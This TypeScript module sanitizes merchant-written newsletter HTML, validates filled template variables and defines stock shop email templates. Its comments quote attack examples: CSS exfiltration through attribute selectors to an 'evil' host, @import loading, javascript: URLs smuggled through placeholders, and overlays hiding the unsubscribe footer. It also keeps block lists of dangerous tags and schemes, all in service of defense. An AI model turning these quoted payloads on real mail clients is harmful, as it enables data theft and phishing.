// Shared, dependency-free email HTML tools (client preview + server send).
// Custom newsletter HTML is always sanitized here before preview AND before
// sending: scripts/frames/forms/event handlers and unsafe URLs never ship.
import {isPublicHttpUrl,isSafeActionLink,isLoopbackHost} from './url-guard';

const BLOCKED_TAGS = ['script','iframe','object','embed','form','input','textarea','select','option','link','meta','base','title','noscript','svg','math','video','audio','source','canvas','frame','frameset','applet','button',
  // dec29-next63: raw-text shells — <plaintext> turned the rest of the
  // mail (incl. the platform unsubscribe footer appended after the
  // designed HTML) into inert text; xmp/listing render markup raw.
  'plaintext','xmp','listing','isindex','keygen'];
const ALLOWED_ATTRS = new Set(['href','src','alt','title','width','height','align','valign','bgcolor','color','border','cellpadding','cellspacing','colspan','rowspan','style','class','target','rel','role','aria-label']);

function safeUrl(v: string, isSrc: boolean): string | null {
  const t = v.trim().replace(/[\u0000-\u0020]/g, '');
  if (!t) return null;
  // Public http(s) only: loopback links/images in a mailed newsletter
  // probe each recipient's machine; userinfo hosts phish under a
  // trusted-looking prefix.
  if (/^https?:\/\//i.test(t)) return isPublicHttpUrl(t) ? t : null;
  if (/^(mailto:|tel:)/i.test(t)) return isSafeActionLink(t) ? t : null; // dec29-next64: no bcc/header mailto in mailed HTML
  if (isSrc && /^data:image\/(png|jpe?g|gif|webp);base64,/i.test(t)) return t;
  if (t.startsWith('#')) return t;
  // dec30-next100: the old blanket '{{' exemption let ANY placeholder
  // prefix manufacture a banned URL at fill time (sanitize-then-fill:
  // href="{{name}}javascript:…" fills name blank and ships the scheme;
  // href="{{store}}" ships whatever the store name spells). Only the
  // two URL variables may stand in for a URL, with an optional
  // path/query/fragment suffix that cannot change scheme or host.
  // fillEmailVars revalidates the filled value as the second gate.
  if (/^\{\{\s*(store_url|unsubscribe_url)\s*\}\}(?:[/?#][^\s"'<>\\]*)?$/i.test(t)) return t;
  return null;
}
/** Probe form for CSS checks: comments removed and escapes decoded,
 *  because browsers do both before parsing — `@\69 mport` and
 *  `position:\66 ixed` must probe as @import / position:fixed. */
/** Linear comment strip (dec30-next97): the lazy regex rescanned to
 *  EOF at every unclosed '/*' — quadratic on comment-open soup. An
 *  unclosed comment is kept verbatim, exactly as the regex left it. */
export function stripCssComments(css: string, replacement: string): string {
  let out = '', i = 0;
  for (;;) {
    const start = css.indexOf('/*', i);
    if (start === -1) return out + css.slice(i);
    const end = css.indexOf('*/', start + 2);
    if (end === -1) return out + css.slice(i);
    out += css.slice(i, start) + replacement;
    i = end + 2;
  }
}
function cssProbe(css: string): string {
  return stripCssComments(css, ' ')
    .replace(/\\([0-9a-fA-F]{1,6})\s?/g, (_, h) => {
      const cp = parseInt(h, 16);
      return cp > 0 && cp <= 0x10ffff ? String.fromCodePoint(cp) : '�';
    })
    .replace(/\\([\s\S])/g, '$1')
    .toLowerCase();
}
/** Lengths in a declaration value, normalised to px-ish magnitudes
 *  (em/rem x16, %/vw/vh kept raw — callers cap those separately). */
function lengthsOf(value: string): { n: number; unit: string }[] {
  return [...value.matchAll(/(-?\d+(?:\.\d+)?)(px|em|rem|%|vw|vh|pt)?\b/g)]
    .map(m => ({ n: parseFloat(m[1]) * (m[2] === 'em' || m[2] === 'rem' ? 16 : 1), unit: m[2] || '' }));
}
/** dec30-next84: overlay / footer-hiding declarations. Designed email
 *  HTML is concatenated BEFORE the platform unsubscribe footer with no
 *  containing wrapper (marketing/newsletter render + preview), so an
 *  absolute inset:0 layer or a huge spacer covers/displaces the real
 *  unsubscribe link (a fake one can sit on top), and a <style> rule
 *  whose selector can match the footer (bare element/universal — the
 *  footer carries no class/id) can hide it outright. next63 blocked
 *  fixed/sticky + attribute selectors; absolute, high z-index,
 *  transform/animation displacement and element-selector hiding were
 *  the siblings. `footerCapable` adds the hide-the-footer set; inline
 *  styles and class rules keep hiding their OWN element (preheaders). */
function declarationDangerous(probe: string, footerCapable: boolean): boolean {
  const m = /^([a-z-]+)\s*:\s*([\s\S]+)$/.exec(probe.trim());
  if (!m) return false;
  const prop = m[1], value = m[2].replace(/!important\s*$/, '').trim();
  // var() manufacture: `--x:100000px;height:var(--x)` / `display:var(--x)`
  // must not smuggle a value the literal checks below would refuse.
  if (/\bvar\s*\(/.test(value) && /^(position|z-index|transform|translate|scale|zoom|margin|padding|inset|top|right|bottom|left|height|width|min-height|min-width|max-height|max-width|font-size|line-height|display|visibility|content-visibility|opacity|color|clip|filter|text-indent)/.test(prop))
    return true;
  if (prop === 'position') return /^(absolute|fixed|sticky)\b/.test(value) || /\bvar\s*\(/.test(value);
  if (prop === 'translate') return /\bcalc\s*\(/.test(value) || lengthsOf(value).some(l => Math.abs(l.n) > 100);
  if (prop === 'scale') { const s = parseFloat(value); return /\bcalc\s*\(/.test(value) || (Number.isFinite(s) && Math.abs(s) > 1.5); }
  if (prop === 'zoom') { const z = parseFloat(value); return Number.isFinite(z) && (value.includes('%') ? z > 200 : z > 2); }
  if (prop === 'z-index') {
    if (/\b(var|calc)\s*\(/.test(value)) return true;
    const z = parseInt(value, 10);
    return Number.isFinite(z) && z > 10;
  }
  if (/^(animation|transition)(-|$)/.test(prop)) return true; // motion = displacement over the footer
  if (prop === 'transform') {
    if (/\b(matrix|matrix3d|perspective|calc)\s*\(/.test(value)) return true;
    for (const s of value.matchAll(/scale[xy]?\s*\(\s*(-?[\d.]+)/g))
      if (Math.abs(parseFloat(s[1])) > 1.5) return true;
    for (const t of value.matchAll(/translate[xy]?\s*\(([^)]*)\)/g))
      if (lengthsOf(t[1]).some(l => Math.abs(l.n) > 100)) return true;
    for (const s of value.matchAll(/skew[xy]?\s*\(\s*(-?[\d.]+)deg/g))
      if (Math.abs(parseFloat(s[1])) > 45) return true;
    return false;
  }
  if (/^margin(-|$)/.test(prop) || prop === 'text-indent')
    return lengthsOf(value).some(l => l.n < -100);
  if (/^(top|right|bottom|left|inset)(-|$)/.test(prop))
    return lengthsOf(value).some(l => Math.abs(l.n) > 100);
  if (/^(height|min-height|width|min-width)$/.test(prop))
    return lengthsOf(value).some(l => (l.unit === '%' || l.unit === 'vw' || l.unit === 'vh' ? l.n > 500 : l.n > 2000));
  if (/^padding(-|$)/.test(prop))
    return lengthsOf(value).some(l => l.n > 500);
  if (prop === 'font-size' && lengthsOf(value).some(l => l.n > 200)) return true;
  if (prop === 'line-height' && lengthsOf(value).some(l => l.unit && l.n > 200)) return true;
  if (!footerCapable) return false;
  // Rules that can match the footer itself must not hide/shrink it.
  if (prop === 'display') return /^none\b/.test(value);
  if (prop === 'visibility' || prop === 'content-visibility')
    return /^(hidden|collapse)\b/.test(value);
  if (prop === 'opacity') {
    const o = parseFloat(value);
    return Number.isFinite(o) && (value.includes('%') ? o < 10 : o < 0.1);
  }
  if (prop === 'color')
    return /^transparent\b/.test(value) || /rgba\([^)]*,\s*0(?:\.0+)?\s*\)/.test(value);
  if (prop === 'font-size') return lengthsOf(value).some(l => l.n < 6);
  if (prop === 'line-height') return lengthsOf(value).some(l => l.n === 0);
  if (/^(height|width|max-height|max-width)$/.test(prop))
    return lengthsOf(value).some(l => l.n === 0);
  if (prop === 'clip' || prop === 'clip-path') return true;
  if (prop === 'filter') return /opacity\s*\(\s*0/.test(value);
  return false;
}
function safeStyle(v: string, footerCapable = false): string {
  return v.split(';').map(d => d.trim()).filter(d => {
    if (!d) return false;
    const probe = cssProbe(d);
    if (/expression|javascript:|vbscript:|-moz-binding|behavior\s*:/.test(probe)) return false;
    if (declarationDangerous(probe, footerCapable)) return false;
    // dec29-next63: var() indirection — `--p:fixed;position:var(--p)`
    // computed to the same overlay the literal check blocks (the
    // custom-section sanitizer already refused this; email missed it).
    if (/^(position|z-index)\s*:[^;]*\bvar\s*\(/.test(probe)) return false;
    // EVERY url() layer, not just the first: a safe first background
    // must not smuggle a protocol-relative/private second layer.
    for (const url of probe.matchAll(/url\(\s*['"]?([^'")]+)/g)) {
      const u = url[1].trim();
      if (!/^data:image\/(png|jpe?g|gif|webp)(;|,|$)/.test(u) && !isPublicHttpUrl(u)) return false; // svg data: can carry script
    }
    if (/image-set\s*\(|cross-fade\s*\(|element\s*\(|paint\s*\(/.test(probe)) return false;
    return true;
  }).join('; ');
}
/** Rebuild a <style> block rule by rule (dec30-next84): @keyframes and
 *  unknown at-rules drop, @media/@supports inner rules are filtered
 *  the same way, and a selector with no class/id (it can match the
 *  class-less unsubscribe footer) loses hiding declarations while
 *  legit resets (`p{margin:0}`) and class rules survive. */
function safeStyleBlock(css: string, depth = 0): string {
  const out: string[] = [];
  let i = 0;
  while (i < css.length) {
    let prelude = '', quote = '';
    while (i < css.length) {
      const c = css[i];
      if (quote) { prelude += c; if (c === quote) quote = ''; i++; continue; }
      if (c === '"' || c === "'") { quote = c; prelude += c; i++; continue; }
      if (c === '{' || c === ';') break;
      prelude += c; i++;
    }
    if (prelude.includes('}')) prelude = prelude.slice(prelude.lastIndexOf('}') + 1);
    prelude = prelude.trim();
    if (i >= css.length) break;
    if (css[i] === ';') { i++; continue; } // @import etc. already hard-dropped above
    i++;
    let depth = 1, body = ''; quote = '';
    while (i < css.length && depth > 0) {
      const c = css[i];
      if (quote) { body += c; if (c === quote) quote = ''; i++; continue; }
      if (c === '"' || c === "'") { quote = c; body += c; i++; continue; }
      if (c === '{') depth++;
      else if (c === '}') { depth--; if (depth === 0) { i++; break; } }
      body += c; i++;
    }
    if (!prelude) continue;
    if (/^@(media|supports|layer|container)\b/i.test(prelude)) {
      // dec30-next97: nesting depth was input/9 with the body re-copied
      // per level (quadratic + stack depth). Legit mail nests 1-2 deep;
      // beyond 8 the group drops whole (fail closed).
      if (depth >= 8) continue;
      const inner = safeStyleBlock(body, depth + 1);
      if (inner) out.push(`${prelude}{${inner}}`);
      continue;
    }
    if (prelude.startsWith('@')) continue; // @keyframes/@font-face/unknown: drop
    // A class/id inside :not(.x)/:is(...) does not scope the rule away
    // from the footer — only one outside pseudo-function arguments does.
    const footerCapable = prelude.split(',')
      .some(sel => !/[.#]/.test(sel.replace(/\([^)]*\)/g, '')));
    const decls = safeStyle(body, footerCapable);
    if (decls) out.push(`${prelude}{${decls}}`);
  }
  return out.join('\n');
}

const BLOCKED_SET = new Set(BLOCKED_TAGS);
const VOID_BLOCKED = new Set(['embed','input','link','meta','base','source','frame','isindex','keygen']);

/** Find `</name ...>` at/after `from` (linear indexOf scan). */
function findCloseTag(html: string, from: number, name: string): { start: number; end: number } | null {
  let pos = from;
  for (;;) {
    const lt = html.indexOf('</', pos);
    if (lt === -1) return null;
    if (html.slice(lt + 2, lt + 2 + name.length).toLowerCase() === name) {
      let j = lt + 2 + name.length;
      while (j < html.length && /\s/.test(html[j])) j++;
      if (html[j] === '>') return { start: lt, end: j + 1 };
    }
    pos = lt + 2;
  }
}

/** Rebuild a <style> block's CSS, or '' to drop it (next63/next84 rules). */
function rebuiltStyle(css: string): string {
  // Probe the decoded form: `@\69 mport url(https://evil/x.css)`
  // passed the literal @import check and loaded external CSS in
  // the preview/webmail. Any @import, overlay, or non-public
  // url() (every layer) drops the whole block.
  const probe = cssProbe(css);
  if (/@import|@font-face|expression|javascript:|vbscript:|-moz-binding|behavior\s*:|position\s*:\s*(fixed|sticky)\b/.test(probe))
    return '';
  // dec29-next63: attribute-VALUE selectors are the CSS exfiltration /
  // hide-the-footer channel (`a[href*="unsubscribe"]{display:none}`,
  // `input[value^=a]{background:url(https://evil/?a)}` in webmail);
  // presence selectors and class/element rules stay. var() position/
  // z-index indirection drops the block like the inline path.
  if (/\[[^\]]*[~|^$*]?=/.test(probe)) return '';
  if (/(?:^|[;{])\s*(position|z-index)\s*:[^;}]*\bvar\s*\(/.test(probe)) return '';
  for (const url of probe.matchAll(/url\(\s*['"]?([^'")]+)/g)) {
    const u = url[1].trim();
    if (!/^data:image\/(png|jpe?g|gif|webp)(;|,|$)/.test(u) && !isPublicHttpUrl(u)) return '';
  }
  // dec30-next84: never ship the block verbatim — rebuild it so
  // element/universal selectors cannot hide the unsubscribe footer
  // appended after this HTML and class rules cannot overlay it.
  return safeStyleBlock(stripCssComments(css, ' '));
}

export function sanitizeEmailHtml(input: string): string {
  let html = String(input || '').slice(0, 120000);
  // Unwrap document shells, keep the body content. Manual linear scan
  // (dec30-next97): the <body[^>]*>…</body> regex rescanned to EOF at
  // every unclosed <body> in body-open soup.
  {
    let pos = 0, openEnd = -1;
    for (;;) {
      const lt = html.indexOf('<', pos);
      if (lt === -1) break;
      if (html.slice(lt + 1, lt + 5).toLowerCase() === 'body') {
        const gt = html.indexOf('>', lt + 5);
        if (gt === -1) break;
        openEnd = gt + 1;
        break;
      }
      pos = lt + 1;
    }
    if (openEnd !== -1) {
      const close = findCloseTag(html, openEnd, 'body');
      if (close) html = html.slice(openEnd, close.start);
    }
  }
  // Single linear tokenizer pass (dec30-next97). The old pipeline ran
  // 31 blocked-tag pair regexes + a style regex + an attribute-scrub
  // regex over the whole 120k design, each quadratic on unclosed-tag
  // soup ('<div ' x 24000 ≈ 8-24s), and this runs per recipient in
  // both campaign send loops. Tag names now include '_'/. /':' so
  // custom elements (<div_x onclick=…>) are scrubbed instead of
  // shipping verbatim, and an unclosed tag/style/comment tail drops
  // whole instead of swallowing the unsubscribe footer appended
  // after the design.
  const out: string[] = [];
  const escVal = (v: string) => v.replace(/"/g, '&quot;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
  let i = 0;
  while (i < html.length) {
    const lt = html.indexOf('<', i);
    if (lt === -1) { out.push(html.slice(i)); break; }
    if (lt > i) out.push(html.slice(i, lt));
    if (html.startsWith('<!--', lt)) {
      const end = html.indexOf('-->', lt + 4);
      if (end === -1) break; // unclosed comment would comment out the footer
      i = end + 3; continue;
    }
    if (html.startsWith('<!', lt) || html.startsWith('<?', lt)) {
      const end = html.indexOf('>', lt + 2);
      if (end === -1) break;
      i = end + 1; continue;
    }
    let j = lt + 1;
    const closing = html[j] === '/';
    if (closing) j++;
    if (!/[a-zA-Z]/.test(html[j] || '')) { out.push('<'); i = lt + 1; continue; }
    const nameStart = j;
    while (j < html.length && /[a-zA-Z0-9_:\-.]/.test(html[j])) j++;
    const tag = html.slice(nameStart, j).toLowerCase();
    const gt = html.indexOf('>', j);
    if (gt === -1) break; // unclosed tag tail would swallow the footer
    const attrs = html.slice(j, gt);
    i = gt + 1;
    if (closing) {
      if (!BLOCKED_SET.has(tag)) out.push(`</${tag}>`);
      continue;
    }
    if (tag === 'style') {
      const close = findCloseTag(html, i, 'style');
      if (!close) break; // unclosed <style> would style-swallow the footer
      const rebuilt = rebuiltStyle(html.slice(i, close.start));
      if (rebuilt) out.push(`<style>${rebuilt}</style>`);
      i = close.end;
      continue;
    }
    if (BLOCKED_SET.has(tag)) {
      if (VOID_BLOCKED.has(tag) || /\/\s*$/.test(attrs)) continue;
      // Drop with content, depth-counting the same tag.
      let depth = 1;
      while (i < html.length && depth > 0) {
        const nlt = html.indexOf('<', i);
        if (nlt === -1) { i = html.length; break; }
        let k = nlt + 1;
        const nClosing = html[k] === '/';
        if (nClosing) k++;
        if (!/[a-zA-Z]/.test(html[k] || '')) { i = nlt + 1; continue; }
        const ns = k;
        while (k < html.length && /[a-zA-Z0-9_:\-.]/.test(html[k])) k++;
        const nTag = html.slice(ns, k).toLowerCase();
        const ngt = html.indexOf('>', k);
        if (ngt === -1) { i = html.length; break; }
        if (nTag === tag) depth += nClosing ? -1 : 1;
        i = ngt + 1;
      }
      continue;
    }
    // Attribute scrubbing on every remaining tag.
    const kept: string[] = [];
    const re = /([a-zA-Z-]+)(?:\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s"'`=<>]+)))?/g;
    let a: RegExpExecArray | null;
    while ((a = re.exec(attrs))) {
      const name = a[1].toLowerCase();
      const val = a[2] ?? a[3] ?? a[4] ?? '';
      if (!ALLOWED_ATTRS.has(name) || name.startsWith('on')) continue;
      if (name === 'href' || name === 'src') {
        const u = safeUrl(val, name === 'src');
        if (!u) continue;
        kept.push(`${name}="${escVal(u)}"`);
      } else if (name === 'style') {
        const s = safeStyle(val); if (s) kept.push(`style="${escVal(s)}"`);
      } else if (name === 'class') {
        // Platform classes are position:fixed chrome in app CSS; the
        // dashboard preview must not borrow them (next63, cf. sanitize).
        const toks = val.split(/\s+/).filter(tok => tok && !/^sv-/i.test(tok));
        if (toks.length) kept.push(`class="${escVal(toks.join(' '))}"`);
      } else if ((name === 'width' || name === 'height') && /^\d+$/.test(val.trim()) && Number(val) > 2000) {
        continue; // dec30-next84: giant spacer table/img displaces the footer
      } else if ((name === 'colspan' || name === 'rowspan') && /^\d+$/.test(val.trim()) && Number(val) > 100) {
        continue;
      } else if (name === 'target') kept.push('target="_blank" rel="noopener noreferrer"');
      else if (name !== 'rel') kept.push(`${name}="${escVal(val)}"`);
    }
    out.push(`<${tag}${kept.length ? ' ' + kept.join(' ') : ''}>`);
  }
  return out.join('').trim();
}

export function htmlToText(html: string): string {
  let s = sanitizeEmailHtml(html);
  // Linear style/tag strip (dec30-next97): <style[\s\S]*?</style> and
  // <[^>]+> were quadratic on the unclosed-tag text the sanitizer
  // legitimately passes through.
  {
    const parts: string[] = [];
    let i = 0;
    for (;;) {
      const lt = s.indexOf('<style', i);
      if (lt === -1) { parts.push(s.slice(i)); break; }
      const close = findCloseTag(s, lt + 6, 'style');
      if (!close) { parts.push(s.slice(i)); break; }
      parts.push(s.slice(i, lt));
      i = close.end;
    }
    s = parts.join('');
  }
  s = s.replace(/<br\s*\/?>/gi, '\n').replace(/<\/(p|div|h[1-6]|li|tr|table)>/gi, '\n');
  {
    const parts: string[] = [];
    let i = 0;
    for (;;) {
      const lt = s.indexOf('<', i);
      if (lt === -1) { parts.push(s.slice(i)); break; }
      const gt = s.indexOf('>', lt + 1);
      if (gt === -1) { parts.push(s.slice(i)); break; }
      parts.push(s.slice(i, lt));
      i = gt + 1;
    }
    s = parts.join('');
  }
  return s
    .replace(/&nbsp;/gi, ' ').replace(/&amp;/gi, '&').replace(/&lt;/gi, '<').replace(/&gt;/gi, '>')
    .replace(/&quot;/gi, '"').replace(/&#39;|&apos;/gi, "'")
    .replace(/[ \t]+/g, ' ').replace(/\n{3,}/g, '\n\n').trim();
}

/** Fill {{name}} {{store}} {{subject}} {{unsubscribe_url}} style variables. */
export function fillEmailVars(html: string, vars: Record<string, string>): string {
  // Values are escaped: filling runs after sanitizing, so an unescaped
  // store/customer name could inject markup into the sent email. URLs
  // survive escaping (& -> &amp; is correct inside href).
  const esc = (v: string) => v.replace(/&/g, '&amp;').replace(/</g, '&lt;')
    .replace(/>/g, '&gt;').replace(/"/g, '&quot;');
  // dec30-next78: {{constructor}} resolved via the prototype chain to a
  // function and esc() crashed the campaign send; unknown vars are blank.
  const filled = html.replace(/\{\{\s*([a-z_]+)\s*\}\}/gi, (_m, k) => {
    const key = k.toLowerCase();
    const v = Object.prototype.hasOwnProperty.call(vars, key) ? vars[key] : '';
    return esc(typeof v === 'string' ? v : '');
  });
  // dec30-next100: substitution runs AFTER sanitizing, so a filled
  // value can manufacture what the sanitizer refused — a banned URL
  // scheme/host in href/src (blank {{name}} prefix, store/subject
  // spelling the URL), overlay/spacer declarations in style
  // (style="color:{{subject}}" + subject "red;position:fixed;…"
  // defeats the next84 footer-overlay rules), platform sv- classes,
  // or giant width/height spacers. esc() only stops quote breakout.
  // Revalidate those attributes on the FILLED markup (the sanitizer
  // emits double-quoted attrs; single/unquoted handled too) and drop
  // manufactured values to '#' / scrubbed CSS. Safe values ship
  // byte-identical. Dev loopback store_url (localhost test sends)
  // stays; production loopback never does.
  const decode = (v: string) => v
    .replace(/&#x([0-9a-f]+);/gi, (_m, h) => String.fromCodePoint(parseInt(h, 16) || 0))
    .replace(/&#(\d+);/g, (_m, d) => String.fromCodePoint(parseInt(d, 10) || 0))
    .replace(/&quot;/gi, '"').replace(/&#39;|&apos;/gi, "'")
    .replace(/&lt;/gi, '<').replace(/&gt;/gi, '>').replace(/&amp;/gi, '&');
  const escVal = (v: string) => v.replace(/"/g, '&quot;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
  const finalUrlOk = (v: string, isSrc: boolean): boolean => {
    if (v.includes('{{')) return false; // unfilled placeholder is not a URL
    if (safeUrl(v, isSrc)) return true;
    if (process.env.NODE_ENV !== 'production') {
      try { const u = new URL(v.trim());
        return (u.protocol === 'http:' || u.protocol === 'https:')
          && !u.username && !u.password && isLoopbackHost(u.hostname); } catch { return false; }
    }
    return false;
  };
  // Same manufacture inside a <style> block: a filled subject/store
  // value carrying braces/semicolons mints new rules (body{display:
  // none}, fixed overlays) the rebuiltStyle gate never saw. Rebuild
  // the filled CSS through that same gate; legit blocks are already
  // rebuilt, so re-rebuilding is idempotent.
  const styleScrubbed = filled.replace(/<style>([\s\S]*?)<\/style>/gi,
    (_m, css) => { const rebuilt = rebuiltStyle(decode(css));
      return rebuilt ? `<style>${rebuilt}</style>` : ''; });
  return styleScrubbed.replace(/<[^>]*>/g, (tag) =>
    tag.replace(/\b(href|src|style|class|width|height|colspan|rowspan)\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s"'`=<>]+))/gi,
      (m, attrRaw, dq, sq, uq) => {
        const attr = String(attrRaw).toLowerCase();
        const decoded = decode(dq ?? sq ?? uq ?? '');
        if (attr === 'href' || attr === 'src')
          return finalUrlOk(decoded, attr === 'src') ? m : `${attr}="#"`;
        if (attr === 'style') {
          const scrubbed = safeStyle(decoded);
          const decls = (s: string) => s.split(';').map(d => d.trim()).filter(Boolean);
          return JSON.stringify(decls(decoded)) === JSON.stringify(decls(scrubbed))
            ? m : scrubbed ? `style="${escVal(scrubbed)}"` : '';
        }
        if (attr === 'class') {
          const toks = decoded.split(/\s+/).filter(tok => tok && !/^sv-/i.test(tok));
          return toks.join(' ') === decoded.trim() ? m
            : toks.length ? `class="${escVal(toks.join(' '))}"` : '';
        }
        const cap = attr === 'colspan' || attr === 'rowspan' ? 100 : 2000;
        return /^\d+$/.test(decoded.trim()) && Number(decoded) > cap ? '' : m;
      }));
}

export interface EmailTemplate { id: string; name: string; subject: string; html: string }
const wrap = (inner: string, bg = '#f4f7ec') =>
  `<div style="background:${bg};padding:32px 16px;font-family:Arial,Helvetica,sans-serif"><div style="max-width:600px;margin:0 auto;background:#ffffff;border-radius:24px;padding:36px 34px">${inner}</div></div>`;
const btn = (label: string, bg = '#65a30d', color = '#ffffff') =>
  `<p style="margin:26px 0 6px"><a href="{{store_url}}" style="display:inline-block;background:${bg};color:${color};text-decoration:none;font-weight:700;padding:14px 30px;border-radius:999px">${label}</a></p>`;

export const EMAIL_TEMPLATES: EmailTemplate[] = [
  { id: 'clean', name: 'Clean announcement', subject: 'Something new from {{store}}',
    html: wrap(`<p style="margin:0 0 4px;color:#4d7c0f;font-weight:800;letter-spacing:2px;font-size:13px">{{store}}</p><h1 style="margin:0 0 16px;color:#111827;font-size:28px;line-height:1.25">Assalam o Alaikum {{name}},</h1><p style="margin:0 0 16px;line-height:1.65;color:#374151;font-size:16px">Write your news here. Edit any text, colour or button in the HTML — the preview updates live.</p>${btn('Shop now')}`) },
  { id: 'sale', name: 'Sale / offer', subject: 'Sale is live — up to 50% off',
    html: wrap(`<p style="margin:0;text-align:center;color:#dc2626;font-weight:800;letter-spacing:3px;font-size:13px">LIMITED TIME</p><h1 style="margin:8px 0;text-align:center;color:#111827;font-size:40px">SALE IS LIVE</h1><p style="margin:0 0 8px;text-align:center;line-height:1.65;color:#374151;font-size:17px">Up to <b>50% off</b> your favourites, {{name}}. When it is gone, it is gone.</p><div style="text-align:center">${btn('Grab the deal', '#dc2626')}</div>`, '#fef2f2') },
  { id: 'product', name: 'New product', subject: 'Just landed: our newest arrival',
    html: wrap(`<div style="background:linear-gradient(135deg,#ecfccb,#bef264);border-radius:16px;padding:64px 20px;text-align:center;color:#365314;font-weight:800;font-size:20px">Your product photo here</div><h1 style="margin:20px 0 10px;color:#111827;font-size:26px">Just landed</h1><p style="margin:0 0 6px;line-height:1.65;color:#374151;font-size:16px">Meet our newest arrival. Replace the image link above with your product photo.</p><p style="margin:10px 0;color:#4d7c0f;font-weight:800;font-size:20px">Rs 2,999</p>${btn('View product')}`) },
  { id: 'dark', name: 'Dark premium', subject: 'A note from {{store}}',
    html: wrap(`<p style="margin:0 0 4px;color:#a3e635;font-weight:800;letter-spacing:2px;font-size:13px">{{store}}</p><h1 style="margin:0 0 16px;color:#ffffff;font-size:28px;line-height:1.25">Hello {{name}},</h1><p style="margin:0 0 16px;line-height:1.65;color:#d1d5db;font-size:16px">Your message here, on a dark premium canvas.</p>${btn('Explore', '#a3e635', '#1a2e05')}`, '#0b1020').replace('background:#ffffff', 'background:#141a2e') },
  { id: 'welcome', name: 'Welcome', subject: 'Welcome to {{store}}',
    html: wrap(`<h1 style="margin:0 0 14px;color:#111827;font-size:28px">Welcome, {{name}}!</h1><p style="margin:0 0 16px;line-height:1.65;color:#374151;font-size:16px">Thanks for joining {{store}}. You will be first to hear about new arrivals and offers.</p>${btn('Start shopping')}`) },
  { id: 'eid', name: 'Eid greeting', subject: 'Eid Mubarak from {{store}}',
    html: wrap(`<p style="margin:0;text-align:center;color:#b45309;font-weight:800;letter-spacing:3px;font-size:13px">EID MUBARAK</p><h1 style="margin:10px 0;text-align:center;color:#111827;font-size:34px">Chaand Raat Mubarak, {{name}}!</h1><p style="margin:0 0 8px;text-align:center;line-height:1.65;color:#374151;font-size:16px">Celebrate with something special from {{store}} — festive picks are live now.</p><div style="text-align:center">${btn('Shop Eid picks', '#b45309')}</div>`, '#fffbeb') },
  { id: 'thanks', name: 'Thank you', subject: 'Thank you for shopping with {{store}}',
    html: wrap(`<h1 style="margin:0 0 14px;color:#111827;font-size:28px">Thank you, {{name}} 💚</h1><p style="margin:0 0 16px;line-height:1.65;color:#374151;font-size:16px">Your support means everything to {{store}}. Here is a little something for your next order — use code <b>THANKYOU10</b> for 10% off.</p>${btn('Shop again')}`) },
  { id: 'winback', name: 'We miss you', subject: 'We miss you, {{name}}',
    html: wrap(`<h1 style="margin:0 0 14px;color:#111827;font-size:28px">It has been a while, {{name}}</h1><p style="margin:0 0 16px;line-height:1.65;color:#374151;font-size:16px">New arrivals just landed at {{store}} and we saved you a look. Come see what changed.</p>${btn('See what is new')}`) },
  { id: 'blank', name: 'Blank canvas', subject: '',
    html: wrap(`<h1 style="margin:0 0 14px;color:#111827;font-size:26px">Your heading</h1><p style="margin:0;line-height:1.65;color:#374151;font-size:16px">Start designing…</p>`) },
];

export const EMAIL_BLOCKS: { label: string; html: string }[] = [
  { label: 'Heading', html: '<h2 style="margin:20px 0 10px;color:#111827;font-size:22px">Heading</h2>' },
  { label: 'Paragraph', html: '<p style="margin:0 0 16px;line-height:1.65;color:#374151;font-size:16px">Write something…</p>' },
  { label: 'Button', html: btn('Click here') },
  { label: 'Image', html: '<img src="https://placehold.co/600x300/png" alt="" width="600" style="width:100%;border-radius:16px;display:block;margin:16px 0">' },
  { label: 'Divider', html: '<hr style="border:0;border-top:1px solid #e5e7eb;margin:24px 0">' },
  { label: 'Two columns', html: '<table width="100%" cellpadding="0" cellspacing="0"><tr><td width="50%" style="padding-right:8px;line-height:1.6;color:#374151">Left column text</td><td width="50%" style="padding-left:8px;line-height:1.6;color:#374151">Right column text</td></tr></table>' },
  { label: 'Product card', html: '<div style="border:1px solid #e5e7eb;border-radius:16px;padding:16px;margin:16px 0"><div style="background:linear-gradient(135deg,#ecfccb,#bef264);border-radius:12px;padding:44px 16px;text-align:center;color:#365314;font-weight:700">Product photo</div><p style="margin:12px 0 4px;font-weight:700;color:#111827">Product name</p><p style="margin:0;color:#4d7c0f;font-weight:800">Rs 1,999</p></div>' },
];
